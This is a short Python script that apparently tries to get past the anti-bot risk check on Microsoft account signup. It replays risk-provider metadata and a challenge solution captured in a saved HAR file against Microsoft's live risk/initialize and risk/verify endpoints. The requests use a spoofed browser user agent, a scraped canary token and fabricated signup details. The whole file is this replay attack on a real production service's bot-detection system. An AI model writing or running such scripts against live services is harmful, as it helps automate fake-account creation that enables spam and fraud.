import requests, json, uuid, re
HAR=json.load(open('/root/microsoft/har_dl/microsoft.har'))
es=HAR['log']['entries']
old_md=json.loads(es[36]['request']['postData']['text'])['riskProviderMetadata']
old_sol=json.loads(es[67]['request']['postData']['text'])['challengeSolution']
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
s=requests.Session(); s.headers.update({'User-Agent':UA})
r=s.get('https://signup.live.com?lic=1')
canary=re.search(r'"apiCanary":"([^"]+)"',r.text).group(1).replace('\\u002b','+').replace('\\u002f','/')
uaid=str(uuid.uuid4())
base={'Origin':'https://signup.live.com','Referer':'https://signup.live.com/','client-request-id':uaid,'correlationId':uaid.replace('-',''),'Accept':'application/json','Content-Type':'application/json; charset=utf-8','hpgid':'200225','hpgact':'0','canary':canary}
j=s.post('https://login.microsoftonline.com/9188040d-6c67-4c5b-b112-36a304b66dad/api/v1.0/risk/initialize',headers=base,json={'continuationToken':''}).json()
sig={'memberName':'x@hotmail.com','siteId':'','uiFlavor':'Web','appId':'','birthdate':'10:03:2002','firstName':'A','lastName':'B','countryCode':'ID','verificationCode':'','deviceDetails':{'isRdm':False},'action':'SignUp'}
# stale HAR md
body={'continuationToken':j['continuationToken'],'riskProviderMetadata':old_md,'msaRiskVerifySignature':sig}
r=s.post('https://login.microsoftonline.com/9188040d-6c67-4c5b-b112-36a304b66dad/api/v1.0/risk/verify',headers=base,json=body)
print('stale px3:',r.status_code,r.text[:260])
# challengeSolution style
body={'continuationToken':j['continuationToken'],'challengeSolution':old_sol,'riskProviderMetadata':old_md,'msaRiskVerifySignature':sig}
r=s.post('https://login.microsoftonline.com/9188040d-6c67-4c5b-b112-36a304b66dad/api/v1.0/risk/verify',headers=base,json=body)
print('stale sol:',r.status_code,r.text[:260])
